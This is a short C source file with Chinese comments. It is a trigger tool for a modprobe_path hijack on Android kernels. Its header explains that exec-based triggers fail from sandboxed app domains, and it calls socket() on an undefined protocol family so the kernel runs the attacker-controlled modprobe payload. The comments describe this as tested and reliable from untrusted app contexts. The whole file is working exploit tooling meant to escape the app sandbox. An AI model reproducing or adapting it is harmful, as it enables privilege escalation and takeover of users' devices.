/* SPDX-License-Identifier: MIT */
/*
 * wb_trig_sock.c —— 触发内核 request_module 的最小工具（Termux/app 域友好）
 *
 * 背景（2026-10-06 实测）：
 *   modprobe_path 劫持的经典触发方式是"造一个首 4 字节非可打印的文件并 exec 它"，
 *   内核 search_binary_handler 会 request_module("binfmt-%04x") → call_usermodehelper。
 *   但**从 app 域（u:r:oppo_dcim_app / untrusted_app）exec 该文件不触发**（静默失效，
 *   无 avc、无 binfmt 日志），而同一文件从 shell 域 exec 正常。
 *
 *   改用 **socket(2) 一个不存在的协议族** 触发：
 *     __sock_create() 发现 net_families[fam]==NULL → request_module("net-pf-%d")
 *     → call_module → call_usermodehelper(modprobe_path)。
 *   这是**纯系统调用**，不涉及 exec 权限、不需要写任何文件、不依赖 shell 解析，
 *   实测在 app 域可稳定触发（Termux 内 `python3 -c 'socket.socket(30,1)'` 已验证）。
 *
 * 用法：wb_trig_sock [family]      默认 30（AF_ 未定义族，必然触发 request_module）
 * 退出码：始终 0（触发是否"成功"由 modprobe 载荷是否执行来判断）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>

int main(int argc, char **argv)
{
    long fam = (argc > 1) ? strtol(argv[1], NULL, 0) : 30;
    int fd = socket((int)fam, SOCK_STREAM, 0);
    if (fd >= 0)
        close(fd);
    /* 无论 socket 成功(EAFNOSUPPORT 前的 request_module 已发出)还是失败，
       request_module 都已在 __sock_create 里被调用；此处静默返回。 */
    return 0;
}
